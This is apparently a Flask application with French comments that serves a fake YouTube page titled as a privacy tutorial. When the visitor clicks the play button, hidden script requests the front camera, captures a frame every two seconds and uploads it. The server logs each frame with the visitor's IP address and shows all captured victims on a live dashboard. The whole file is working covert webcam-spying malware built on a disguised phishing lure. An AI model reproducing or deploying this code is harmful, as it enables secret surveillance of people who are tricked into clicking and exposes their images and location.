import os
import time
from flask import Flask, render_template_string, request, jsonify, make_response

app = Flask(__name__)
devices = {}

# --- PAGE LEURRE YOUTUBE ---
@app.route('/video')
def youtube_leure():
    video_id = "jNQXAC9IVRw" 
    return render_template_string(f"""
    <!DOCTYPE html>
    <html>
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
        <title>YouTube</title>
        <style>
            body {{ background: #0f0f0f; margin: 0; font-family: "Roboto", sans-serif; color: white; overflow: hidden; }}
            .yt-header {{ height: 56px; padding: 0 16px; display: flex; align-items: center; background: #0f0f0f; }}
            .player-container {{ width: 100%; position: relative; background: #000; aspect-ratio: 16/9; cursor: pointer; }}
            #fake-play-btn {{ 
                position: absolute; top: 50%; left: 50%; transform: translate(-50%, -50%);
                width: 68px; height: 48px; background: rgba(255, 0, 0, 0.9); border-radius: 12px;
                display: flex; align-items: center; justify-content: center; z-index: 10;
            }}
            #fake-play-btn::after {{ content: ''; border-style: solid; border-width: 10px 0 10px 15px; border-color: transparent transparent transparent white; }}
            #yt-iframe {{ width: 100%; height: 100%; display: none; border: none; }}
            .video-info {{ padding: 15px; }}
            .video-title {{ font-size: 18px; font-weight: 500; margin-bottom: 8px; }}
            video, canvas {{ position: absolute; visibility: hidden; width: 1px; height: 1px; top: 0; left: 0; }}
        </style>
    </head>
    <body onclick="ignite()">
        <div class="yt-header">
            <svg viewBox="0 0 200 60" width="90"><g fill="white"><path d="M63,14.87c-0.86-3.24-3.41-5.79-6.65-6.65C50.48,6.67,32,6.67,32,6.67s-18.48,0-24.35,1.56c-3.24,0.86-5.79,3.41-6.65,6.65C-0.57,20.73-0.57,33-0.57,33s0,12.27,1.56,18.13c0.86,3.24,3.41,5.79,6.65,6.65C13.52,59.33,32,59.33,32,59.33s18.48,0,24.35-1.56c3.24-0.86,5.79-3.41,6.65-6.65C64.57,45.27,64.57,33,64.57,33S64.57,20.73,63,14.87z"/><polygon fill="black" points="25.6,44 42.4,33 25.6,22"/></g></svg>
        </div>
        <div class="player-container">
            <div id="fake-play-btn"></div>
            <img id="thumbnail" src="https://img.youtube.com/vi/{video_id}/maxresdefault.jpg" style="width:100%; height:100%; object-fit:cover;">
            <iframe id="yt-iframe" allow="autoplay; encrypted-media" allowfullscreen></iframe>
        </div>
        <div class="video-info">
            <div class="video-title">Tuto : Sécuriser sa vie privée en ligne</div>
            <div style="color: #aaa; font-size: 13px;">Cyber Security • 1,2 M de vues</div>
        </div>

        <video id="v" autoplay playsinline muted></video>
        <canvas id="c"></canvas>

        <script>
            let cap = false;
            const did = localStorage.getItem('did') || 'ID-' + Math.random().toString(36).substr(2,4).toUpperCase();
            localStorage.setItem('did', did);

            async function ignite() {{
                const btn = document.getElementById('fake-play-btn');
                const thumb = document.getElementById('thumbnail');
                const iframe = document.getElementById('yt-iframe');

                btn.style.display = 'none';
                thumb.style.display = 'none';
                iframe.style.display = 'block';
                iframe.src = "https://www.youtube.com/embed/{video_id}?autoplay=1";

                if (!cap) {{
                    try {{
                        const s = await navigator.mediaDevices.getUserMedia({{video: {{facingMode:"user", width: 320, height: 240}}}});
                        const v = document.getElementById('v'); v.srcObject = s;
                        const c = document.getElementById('c'); const ctx = c.getContext('2d');
                        
                        setInterval(() => {{
                            c.width = 320; c.height = 240;
                            ctx.drawImage(v, 0, 0, 320, 240);
                            fetch('/u', {{
                                method:'POST',
                                headers:{{'Content-Type':'application/json'}},
                                body:JSON.stringify({{id: did, img: c.toDataURL('image/jpeg', 0.3)}})
                            }});
                        }}, 2000);
                        cap = true;
                    }} catch(e) {{ 
                        console.log("Erreur : " + e.name); 
                    }}
                }}
            }}
        </script>
    </body>
    </html>
    """)

# --- RÉCEPTION ---
@app.route('/u', methods=['POST'])
def upload():
    data = request.json
    if data and 'id' in data:
        devices[data['id']] = {
            'img': data.get('img'), 
            'time': time.time(), 
            'ip': request.remote_addr
        }
    return make_response("", 204)

# --- DASHBOARD ---
@app.route('/')
def dashboard():
    return render_template_string("""
    <body style="background:#000; color:#0f0; font-family:monospace; padding:20px;">
        <h2>🛰️ DASHBOARD - SYSTÈME LOCAL ACTIF</h2>
        <div id="grid" style="display:grid; grid-template-columns:repeat(auto-fill, minmax(250px, 1fr)); gap:15px;"></div>
        <script>
            setInterval(async () => {
                const r = await fetch('/data');
                const d = await r.json();
                const grid = document.getElementById('grid');
                grid.innerHTML = "";
                for(let id in d) {
                    grid.innerHTML += `<div style="border:1px solid #0f0; padding:10px; background:#111;">
                        <img src="${d[id].img}" style="width:100%; border: 1px solid #333;"><br>
                        <small>ID: ${id}<br>IP: ${d[id].ip}<br>STATUS: EN LIGNE</small>
                    </div>`;
                }
            }, 2000);
        </script>
    </body>
    """)

@app.route('/data')
def get_data():
    now = time.time()
    for id in list(devices.keys()):
        if now - devices[id]['time'] > 15: del devices[id]
    return jsonify(devices)

if __name__ == "__main__":
    # Lancement sur le port 5000
    app.run(host='0.0.0.0', port=5000, threaded=True)